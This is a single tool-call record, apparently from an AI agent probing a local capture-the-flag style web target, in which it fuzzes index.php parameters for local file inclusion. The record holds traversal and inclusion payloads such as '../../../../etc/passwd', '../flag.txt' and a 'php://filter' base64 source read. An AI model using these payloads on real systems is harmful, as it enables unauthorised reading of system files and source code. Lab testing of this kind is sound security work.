# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 index.php 参数做 LFI/文件包含探测, 以 5628 字节基线对照","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":900,"max-requests":20,"packet":"GET /index.php?{{params(q)}} HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","timeout":10,"variables":{"q":["page=about","page=about.php","page=../flag.txt","page=/flag.txt","page=php://filter/convert.base64-encode/resource=index.php","file=about.php","file=../flag.txt","include=about.php","view=about.php","path=about.php","p=about.php","template=about.php","page=../../../../etc/passwd","page=/etc/passwd","name=about.php","load=about.php"]}},"identifier":"probe_index_params"}
```

